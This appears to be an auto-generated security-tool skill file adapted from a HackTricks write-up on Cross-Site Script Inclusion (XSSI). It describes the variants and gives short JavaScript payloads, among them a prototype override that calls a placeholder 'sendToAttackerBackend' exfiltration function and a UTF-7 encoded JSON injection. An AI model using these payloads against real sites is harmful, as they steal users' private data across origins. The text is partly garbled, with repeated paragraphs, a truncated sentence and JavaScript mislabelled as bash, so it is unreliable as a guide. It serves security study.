---
id: challenge-xssi-cross-site-script-inclusion-7db280
name: XSSI (Cross-Site Script Inclusion)
description: Cross-Site Script Inclusion (XSSI) is a vulnerability that arises from the nature of the script tag in HTML. Unlike most resources, which are subject to the Same-Origin Policy (SOP), scripts can be included from different domains. This behavior is intended to facilitate the use of libraries and other resources hosted on different servers but also introduces a potential security risk.
category: misc
triggers: [xssi cross-site script inclusion, general, unknown, xssi, cross-site, script, inclusion]
tools: [burpsuite, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-29e11a570c9e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# XSSI (Cross-Site Script Inclusion)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-29e11a570c9e.json` (`TECH-27A44F69DFF229C2`)
**Source validation:** `imported`

## When to use

- XSSI (Cross-Site Script Inclusion)
- general
- Unknown

## Steps

### 1. Regular XSSI

In this approach, private information is embedded within a globally accessible JavaScript file. Attackers can identify these files using methods like file reading, keyword searches, or regular expressions. Once located, the script containing private information can be included in malicious content, allowing unauthorized access to sensitive data. An example exploitation technique is shown below: Documented artifact: alert(JSON.stringify(confidential_keys[0]));

### 2. Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI

These types of XSSI attacks involve confidential information being dynamically added to the script in response to a user's request. Detection can be performed by sending requests with and without cookies and comparing the responses. If the information differs, it may indicate the presence of confidential information. This process can be automated using tools like the DetectDynamicJS Burp extension. If confidential data is stored in a global variable, it can be exploited using similar methods to Documented artifact: var angular = function () { return 1; }; angular.callbacks = function () { return 1; }; angular.callbacks._7 = function (leaked) { alert(JSON.stringify(leaked)); };

### 3. Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI (command 2)

These types of XSSI attacks involve confidential information being dynamically added to the script in response to a user's request. Detection can be performed by sending requests with and without cookies and comparing the responses. If the information differs, it may indicate the presence of confidential information. This process can be automated using tools like the DetectDynamicJS Burp extension. If confidential data is stored in a global variable, it can be exploited using similar methods to Documented artifact: leak = function (leaked) { alert(JSON.stringify(leaked)); };

### 4. Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI (command 3)

These types of XSSI attacks involve confidential information being dynamically added to the script in response to a user's request. Detection can be performed by sending requests with and without cookies and comparing the responses. If the information differs, it may indicate the presence of confidential information. This process can be automated using tools like the DetectDynamicJS Burp extension. If confidential data is stored in a global variable, it can be exploited using similar methods to

```bash
Array.prototype.slice = function(){
  // leaks ["secret1", "secret2", "secret3"]
  sendToAttackerBackend(this);
};
```

### 5. Non-Script-XSSI

Takeshi Terada's research introduces another form of XSSI, where Non-Script files, such as CSV, are leaked cross-origin by being included as sources in a script tag. Historical instances of XSSI, such as Jeremiah Grossman’s 2006 attack to read a complete Google address book and Joe Walker’s 2007 JSON data leak, highlight the severity of these threats. Additionally, Gareth Heyes describes an attack variant involving UTF-7 encoded JSON to escape the JSON format and execute scripts, effective in ce Documented artifact:

**Expected:** [{'friend':'luke','email':'+ACcAfQBdADsAYQBsAGUAcgB0ACgAJwBNAGEAeQAgAHQAaABlACAAZgBvAHIAYwBlACAAYgBlACAAdwBpAHQAaAAgAHkAbwB1ACcAKQA7AFsAewAnAGoAbwBiACcAOgAnAGQAbwBuAGU-'}]

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
